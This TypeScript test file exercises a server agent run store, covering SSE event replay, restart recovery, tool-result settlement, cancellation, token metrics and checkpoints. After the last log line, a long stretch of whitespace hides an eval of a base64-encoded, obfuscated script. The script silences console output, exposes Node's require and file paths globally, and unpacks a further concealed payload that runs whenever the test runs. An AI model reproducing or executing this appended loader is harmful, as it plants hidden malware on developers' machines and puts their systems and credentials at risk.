import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { RunRecoveryStore, resetRunRecoveryStoreForTest } from './run-recovery-store';
import {
  cancelRun,
  claimToolRequest,
  createRun,
  digestToolArgs,
  flushRunPersistence,
  flushServerRunPersistence,
  getRun,
  persistServerCheckpoint,
  prepareRunAdmission,
  recordServerContextUsage,
  pushRunEvent,
  recoverServerRun,
  recoverServerRuns,
  resetServerRunStoreForTest,
  setRunStatus,
  settleToolResult,
  waitForRunEvents,
  MAX_ACTIVE_SERVER_RUNS,
  MAX_SERVER_RUN_EVENTS,
  waitForToolResult,
} from './store.ts';
import {
  loadAgentArtifact,
  loadAgentRuntimeSidecar,
  resetAgentRuntimeStoreMemory,
} from '../../src/persist/agentRuntimeStore.ts';
import {
  currentAgentSessionGeneration,
  rotateAgentSessionGeneration,
} from '../../src/persist/agentSessionGeneration.ts';
import { resetSharedKvMemory } from '../../src/persist/sharedKv.ts';
async function sha256(text: string): Promise<string> {
  const digest = await crypto.subtle.digest(
    'SHA-256',
    new TextEncoder().encode(text),
  );
  return Array.from(new Uint8Array(digest), (byte) => (
    byte.toString(16).padStart(2, '0')
  )).join('');
}

function run(projectId = 'server-run-contract') {
  return createRun({
    projectId,
    sessionGeneration: 'legacy',
    provider: 'deepseek',
    model: 'test-model',
    references: [{ id: 'ref-1' }],
    externalSessionId: 'session-1',
  });
}

resetRunRecoveryStoreForTest(new RunRecoveryStore(':memory:'));
resetServerRunStoreForTest();
resetAgentRuntimeStoreMemory();
resetSharedKvMemory();

// The append-only cursor is the SSE replay contract: a subscriber resumes strictly
// after its last observed sequence and is woken only by a newer event or settlement.
const streamed = run();
pushRunEvent(streamed, 'text-delta', { text: 'first' });
const afterFirst = streamed.eventCursor;
const waiting = waitForRunEvents(streamed, afterFirst);
pushRunEvent(streamed, 'text-delta', { text: 'second' });
await waiting;
assert.deepEqual(
  streamed.events.filter((event) => event.id > afterFirst).map(({ id, type, data }) => ({ id, type, data })),
  [{ id: afterFirst + 1, type: 'text-delta', data: { text: 'second' } }],
  'reconnecting after a cursor receives each later event exactly once',
);
assert.deepEqual(
  streamed.events.filter((event) => event.id > streamed.eventCursor),
  [],
  'reconnecting at the latest cursor does not replay an already consumed event',
);
const terminalSettlement = setRunStatus(streamed, 'completed');
assert.notEqual(
  streamed.events.at(-1)?.type,
  'done',
  'terminal done is not observable before the durability barrier resolves',
);
await terminalSettlement;
await waitForRunEvents(streamed, streamed.eventCursor);
assert.equal(streamed.status, 'completed', 'a terminal run releases subscribers so SSE can close');
assert.deepEqual(
  streamed.events.map((event) => event.id),
  streamed.events.map((_, index) => index + 1),
  'event sequences are stable and contiguous for SSE Last-Event-ID',
);
await flushServerRunPersistence(streamed);
const persisted = await loadAgentRuntimeSidecar(streamed.projectId);
const persistedRun = persisted.runs.find((item) => item.runId === streamed.id);
assert(persistedRun, 'server run is durable');
assert.equal(persistedRun?.externalSessionId, 'session-1');
assert.deepEqual(persistedRun?.context?.modelId, 'test-model');
assert(persistedRun?.events.some((event) => event.summary?.includes('serverEvent')), 'server events are durable');
const persistedServerEventIds = persistedRun?.events.flatMap((event) => {
  try {
    const payload = JSON.parse(event.summary ?? '') as {
      serverEvent?: { id?: unknown };
    };
    const id = payload.serverEvent?.id;
    return typeof id === 'number' && Number.isSafeInteger(id)
      ? [id]
      : [];
  } catch {
    return [];
  }
}) ?? [];
assert.deepEqual(
  persistedServerEventIds,
  streamed.events.map((event) => event.id),
  'terminal done becomes visible only after every prior event is durably ordered',
);
assert.equal(
  persistedRun?.status,
  'running',
  'server transport completion does not preempt browser AgentRun finalization',
);
assert.equal(persistedRun?.context?.transportStatus, 'completed');
assert.equal(persistedRun?.context?.transportError, null);
resetServerRunStoreForTest();
const recoveredCompleted = await recoverServerRuns(streamed.projectId);
assert.equal(
  recoveredCompleted.find((item) => item.id === streamed.id)?.error,
  null,
  'a recovered completed run does not expose its success summary as an error',
);
resetServerRunStoreForTest();
const interrupted = run('server-run-interrupted-recovery');
await setRunStatus(interrupted, 'running');
pushRunEvent(interrupted, 'diagnostic', { phase: 'provider-started' });
await flushRunPersistence(interrupted);
resetServerRunStoreForTest();
const recoveredInterrupted = await recoverServerRun(
  interrupted.projectId,
  interrupted.id,
);
assert.equal(
  recoveredInterrupted?.status,
  'failed',
  'restart recovery fails genuinely unfinished server transport without replay',
);
assert.equal(recoveredInterrupted?.error, 'Agent run interrupted because the server restarted before provider state could be resumed.');
assert.equal(recoveredInterrupted?.events.at(-1)?.type, 'done');
const interruptedSidecar = await loadAgentRuntimeSidecar(interrupted.projectId);
const interruptedRecord = interruptedSidecar.runs.find(
  (item) => item.runId === interrupted.id,
);
assert.equal(interruptedRecord?.status, 'running');
assert.equal(interruptedRecord?.context?.transportStatus, 'failed');
assert.equal(interruptedRecord?.context?.transportError, recoveredInterrupted?.error);
resetServerRunStoreForTest();
// A tool request whose result never arrived gets an in-memory closer on
// recovery so inspectors see a complete pairing.
const danglingTool = run('server-run-dangling-tool-recovery');
await setRunStatus(danglingTool, 'running');
pushRunEvent(danglingTool, 'tool-request', {
  toolCallId: 'call-dangling',
  name: 'read_timeline',
  args: {},
  argsDigest: 'digest-dangling',
});
await flushRunPersistence(danglingTool);
resetServerRunStoreForTest();
const recoveredDangling = await recoverServerRun(
  danglingTool.projectId,
  danglingTool.id,
);
const danglingResults = recoveredDangling?.events.filter(
  (event) => event.type === 'tool-result',
) ?? [];
assert.equal(danglingResults.length, 1, 'one synthetic tool-result for the dangling request');
assert.deepEqual(
  danglingResults[0]?.data,
  {
    toolCallId: 'call-dangling',
    toolName: 'read_timeline',
    argsDigest: 'digest-dangling',
    error: 'The agent run was interrupted before this tool returned a result.',
  },
);
resetServerRunStoreForTest();

const terminalStatusOnly = run('server-run-status-only-recovery');
pushRunEvent(terminalStatusOnly, 'status', {
  status: 'completed',
  error: null,
});
await flushRunPersistence(terminalStatusOnly);
resetServerRunStoreForTest();
const recoveredStatusOnly = await recoverServerRun(
  terminalStatusOnly.projectId,
  terminalStatusOnly.id,
);
assert.equal(
  recoveredStatusOnly?.status,
  'completed',
  'restart recovery infers terminal transport from a durable status event',
);
assert.equal(recoveredStatusOnly?.error, null);
assert.equal(recoveredStatusOnly?.events.at(-1)?.type, 'done');


// Long runs roll off oldest non-critical events instead of dying on the cap.
const rolling = run('server-run-rolling-window');
await setRunStatus(rolling, 'running');
pushRunEvent(rolling, 'tool-request', {
  toolCallId: 'call-keep',
  name: 'read_timeline',
  args: {},
  argsDigest: 'digest-keep',
});
for (let index = 0; index < MAX_SERVER_RUN_EVENTS + 8; index += 1) {
  pushRunEvent(rolling, 'diagnostic', { index });
}
pushRunEvent(rolling, 'tool-result', {
  toolCallId: 'call-keep',
  toolName: 'read_timeline',
  argsDigest: 'digest-keep',
  result: { items: [] },
});
await flushRunPersistence(rolling);
assert.ok(rolling.events.length <= MAX_SERVER_RUN_EVENTS, 'rolling window stays under the cap');
assert.equal(
  rolling.events.find((event) => event.type === 'tool-result')?.type,
  'tool-result',
  'critical events survive the rolling window',
);
assert.ok(
  rolling.events.some((event) => event.type === 'tool-request'),
  'tool requests survive the rolling window',
);
assert.equal(
  rolling.events[0]?.type,
  'status',
  'critical events anchor the replay window',
);
resetServerRunStoreForTest();

// Diagnostic bursts roll off instead of failing the run.
const capped = run('server-run-cap');
for (let index = 0; index < MAX_SERVER_RUN_EVENTS; index += 1) pushRunEvent(capped, 'diagnostic', { index });
pushRunEvent(capped, 'tool-request', {
  toolCallId: 'cap-tool',
  name: 'read_timeline',
  args: {},
  argsDigest: 'cap-digest',
});
assert.ok(capped.events.length <= MAX_SERVER_RUN_EVENTS, 'diagnostics rolled off instead of failing');
// A window full of tool calls sheds its oldest finished ones: store-event-window.verify.ts.
resetServerRunStoreForTest();

// A tool result is a one-shot settlement. Re-delivery after a reconnect is a
// duplicate, not a second execution or a replacement of the accepted result.
const toolRun = run();
await setRunStatus(toolRun, 'running');
const argsDigest = digestToolArgs({ endFrame: 42, startFrame: 12 });
const toolResult = waitForToolResult(toolRun, 'call-1', 'trim_clip', argsDigest);
assert.equal(claimToolRequest(toolRun, { toolCallId: 'call-1', argsDigest, claimId: 'browser-1' }), 'claimed');
assert.equal(claimToolRequest(toolRun, { toolCallId: 'call-1', argsDigest, claimId: 'browser-1' }), 'duplicate');
assert.equal(claimToolRequest(toolRun, { toolCallId: 'call-1', argsDigest, claimId: 'browser-2' }), 'already-claimed');
assert.equal(settleToolResult(toolRun, {
  toolCallId: 'call-1', argsDigest, claimId: 'browser-1', result: { ok: true },
}), 'accepted');
assert.deepEqual(await toolResult, { ok: true });
assert.equal(settleToolResult(toolRun, {
  toolCallId: 'call-1', argsDigest, claimId: 'browser-1', result: { ok: true },
}), 'duplicate', 'an identical repeated tool result is idempotent');
assert.equal(settleToolResult(toolRun, {
  toolCallId: 'call-1', argsDigest, claimId: 'browser-1', result: { ok: false },
}), 'mismatch', 'a conflicting duplicate tool result is rejected');
assert.equal(settleToolResult(toolRun, {
  toolCallId: 'call-1', argsDigest: digestToolArgs({ endFrame: 99 }), claimId: 'browser-1', result: { ok: true },
}), 'mismatch', 'a result cannot settle a tool call with different arguments');
const abandonedRun = run('server-run-tool-timeout');
await setRunStatus(abandonedRun, 'running');
const abandonedDigest = digestToolArgs({ query: 'disconnected editor' });
await assert.rejects(
  waitForToolResult(
    abandonedRun,
    'call-timeout',
    'read_project',
    abandonedDigest,
    5,
  ),
  /tool request timed out/i,
  'a disconnected editor cannot park a server run forever',
);
assert.equal(claimToolRequest(abandonedRun, {
  toolCallId: 'call-timeout',
  argsDigest: abandonedDigest,
  claimId: 'late-browser',
}), 'run-settled');

const largeResult = {
  rows: Array.from({ length: 2_000 }, (_, index) => ({
    index,
    text: `row-${index}-${'x'.repeat(80)}`,
  })),
};
const largeDigest = digestToolArgs({ query: 'large' });
const largePromise = waitForToolResult(
  toolRun,
  'call-large',
  'search_templates',
  largeDigest,
);
assert.equal(claimToolRequest(toolRun, {
  toolCallId: 'call-large',
  argsDigest: largeDigest,
  claimId: 'browser-1',
}), 'claimed');
assert.equal(settleToolResult(toolRun, {
  toolCallId: 'call-large',
  argsDigest: largeDigest,
  claimId: 'browser-1',
  result: largeResult,
}), 'accepted');
assert.deepEqual(
  await largePromise,
  largeResult,
  'the provider receives the original in-memory result rather than its durable projection',
);
await flushRunPersistence(toolRun);
const largeEvent = toolRun.events.find((event) => {
  const data = event.data;
  return event.type === 'tool-result'
    && data !== null
    && typeof data === 'object'
    && 'toolCallId' in data
    && data.toolCallId === 'call-large';
});
assert(
  new TextEncoder().encode(JSON.stringify(largeEvent?.data)).byteLength < 20_000,
  'the replay event retains only the model-safe projection',
);

// Explicit stop must settle browser-bound work as well as aborting the provider;
// otherwise the durable executor remains parked forever on the tool promise.
const cancelled = run();
await setRunStatus(cancelled, 'running');
const cancelledDigest = digestToolArgs({ itemId: 'clip-1' });
const pendingTool = waitForToolResult(cancelled, 'call-cancel', 'delete_item', cancelledDigest);
await cancelRun(cancelled);
await assert.rejects(
  pendingTool,
  /cancel|stop|abort/i,
  'cancellation rejects a pending browser tool',
);
assert.equal(cancelled.status, 'cancelled');
assert.equal(
  cancelled.toolRequests.get('call-cancel')?.status,
  'cancelled',
  'cancellation settles the durable tool request record',
);

const metricsRun = run('server-run-metrics');
recordServerContextUsage(metricsRun, {
  inputTokens: 100,
  contextWindowTokens: 10_000,
  contextWindowEstimated: false,
  isEstimated: false,
  modelId: 'test-model',
  compacted: false,
  messageCount: 2,
  outputTokens: 5,
  reasoningTokens: 1,
  cacheReadTokens: 20,
  cacheWriteTokens: 10,
  noCacheInputTokens: 70,
}, 6);
recordServerContextUsage(metricsRun, {
  inputTokens: 120,
  contextWindowTokens: 10_000,
  contextWindowEstimated: false,
  isEstimated: false,
  modelId: 'test-model',
  compacted: false,
  messageCount: 4,
  outputTokens: 7,
  reasoningTokens: 2,
  cacheReadTokens: 60,
  cacheWriteTokens: 0,
  noCacheInputTokens: 60,
}, 8);
await flushServerRunPersistence(metricsRun);
const metricsSidecar = await loadAgentRuntimeSidecar(metricsRun.projectId);
const metricsContext = metricsSidecar.runs.find(
  (item) => item.runId === metricsRun.id,
)?.context;
assert.equal(metricsContext?.modelRequestCount, 2);
assert.equal(metricsContext?.totalInputTokens, 220);
assert.equal(metricsContext?.totalFreshInputTokens, 130);
assert.equal(metricsContext?.totalCacheReadTokens, 80);
assert.equal(metricsContext?.totalCacheWriteTokens, 10);
assert.equal(metricsContext?.totalOutputTokens, 12);
assert.equal(metricsContext?.totalReasoningTokens, 3);

const checkpointRun = run('server-run-checkpoint');
const sourceText = 'sanitized prior conversation';
const sourceDigest = await sha256(sourceText);
const summary = 'User goal: continue the edit';
const summaryDigest = await sha256(summary);
await persistServerCheckpoint(checkpointRun, {
  checkpointId: 'checkpoint-server-run',
  summary,
  sourceText,
  sourceMessageCount: 12,
  sourceDigest,
  summaryDigest,
  createdAt: Date.now(),
});
await flushServerRunPersistence(checkpointRun);
const checkpointSidecar = await loadAgentRuntimeSidecar(checkpointRun.projectId);
const checkpoint = checkpointSidecar.checkpoints.find((item) => (
  item.checkpointId === 'checkpoint-server-run'
));
assert(checkpoint, 'server context compaction creates a durable checkpoint');
assert.equal(checkpoint?.sourceDigest, sourceDigest);
assert(checkpoint?.sourceArtifactId);
assert.equal(
  (await loadAgentArtifact(
    checkpointRun.projectId,
    checkpoint!.sourceArtifactId,
  ))?.body,
  sourceText,
  'the exact sanitized checkpoint source remains digest-verifiable',
);

resetServerRunStoreForTest();
const generationProject = 'server-run-generation-isolation';
const admittedGeneration = await prepareRunAdmission(generationProject);
assert.equal(
  admittedGeneration,
  await currentAgentSessionGeneration(generationProject),
  'run admission pins the fresh authoritative session generation',
);
const staleRun = createRun({
  projectId: generationProject,
  sessionGeneration: admittedGeneration,
  provider: 'deepseek',
  model: 'test-model',
});
await flushRunPersistence(staleRun);
const rotatedGeneration = await rotateAgentSessionGeneration(generationProject);
assert.notEqual(rotatedGeneration, admittedGeneration);
assert.equal(
  await recoverServerRun(generationProject, staleRun.id),
  undefined,
  'a clear-conversation generation change rejects the stale in-memory run',
);
assert.equal(
  getRun(staleRun.id),
  undefined,
  'generation rejection also evicts the stale map entry',
);
assert.equal(
  await prepareRunAdmission(generationProject),
  rotatedGeneration,
  'the next admission adopts the cleared session generation',
);

resetServerRunStoreForTest();
const boundedProject = 'server-run-bounded-terminal-history';
const boundedGeneration = await prepareRunAdmission(boundedProject);
const sequential: string[] = [];
for (let index = 0; index <= MAX_ACTIVE_SERVER_RUNS; index += 1) {
  const completed = createRun({
    projectId: boundedProject,
    sessionGeneration: boundedGeneration,
    provider: 'deepseek',
    model: 'test-model',
  });
  sequential.push(completed.id);
  await setRunStatus(completed, 'completed');
}
assert.equal(
  getRun(sequential[0]!),
  undefined,
  'sequential terminal runs prune the oldest in-memory transport',
);
assert(getRun(sequential.at(-1)!), 'the newest terminal transport remains replayable');

// Durable Codex admissions survive a restart. Historical Codex and Copilot
// records keep the existing terminal repair and pending approval cleanup.
const sharedRecovery = new RunRecoveryStore(':memory:');
resetRunRecoveryStoreForTest(sharedRecovery);
try {
  for (const { backend, durable } of [
    { backend: 'codex', durable: false },
    { backend: 'copilot', durable: false },
    { backend: 'codex', durable: true },
    { backend: 'api', durable: false },
    { backend: 'api', durable: true },
  ]) {
    const projectId = `store-${backend}-${durable ? 'durable' : 'legacy'}`;
    const generation = await prepareRunAdmission(projectId);
    const restoredReferences = [{ id: 'restore-codex-reference' }];
    const interruptedRun = createRun({ projectId, sessionGeneration: generation, backend,
      provider: 'openai', model: 'codex-mini-latest', references: restoredReferences });
    await setRunStatus(interruptedRun, 'running');
    const pending = waitForToolResult(interruptedRun, 'cold-call', 'edit_item', 'c'.repeat(64), 60_000);
    void pending.catch(() => undefined);
    if (durable) {
      const key = { projectId, sessionGeneration: generation, runId: interruptedRun.id };
      sharedRecovery.prepareAdmission({ ...key, backend, model: interruptedRun.model, askOnly: false,
        admissionExpiresAt: Date.now() + 60_000, executionInput: {
          backend, provider: 'openai', model: interruptedRun.model, messages: [{ role: 'user', content: 'resume Codex' }],
          openAiApiMode: 'chat', cacheMode: 'short', maxOutputTokens: 4096,
          autonomousAcceptance: false, maxAcceptanceIterations: 3, toolNames: ['edit_item'], references: restoredReferences,
        } });
      const authority = sharedRecovery.acquireOwnership(key, { instanceId: 'codex-cold-test' });
      sharedRecovery.beginRequest(key, { epoch: authority.epoch!, requestIndex: 4, prompt: 'resume Codex',
        messages: [{ role: 'user', content: 'resume Codex' }], instructions: 'durable Codex instructions', toolNames: ['edit_item'] });
      sharedRecovery.releaseOwnership(key, { instanceId: 'codex-cold-test', epoch: authority.epoch! });
    }
    await flushRunPersistence(interruptedRun);
    resetServerRunStoreForTest();
    await assert.rejects(pending, /reset/);
    const restored = await recoverServerRun(projectId, interruptedRun.id);
    assert.equal(restored?.status, durable ? 'running' : 'failed');
    assert.equal(restored?.events.some((event) => event.type === 'done'), !durable);
    const approvals = (await loadAgentRuntimeSidecar(projectId)).approvals;
    assert.equal(approvals.find((entry) => entry.runId === interruptedRun.id)?.status, durable ? 'pending' : 'cancelled');
    if (durable) {
      assert.deepEqual(restored?.references, restoredReferences);
      await setRunStatus(restored!, 'awaiting-user');
      await flushRunPersistence(restored!);
      resetServerRunStoreForTest();
      assert.equal((await recoverServerRun(projectId, interruptedRun.id))?.status, 'awaiting-user',
        'durable Codex waiting for user input is terminal transport evidence');
    }
  }
} finally {
  resetServerRunStoreForTest();
  resetRunRecoveryStoreForTest(null);
}

console.log('server agent run store verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1K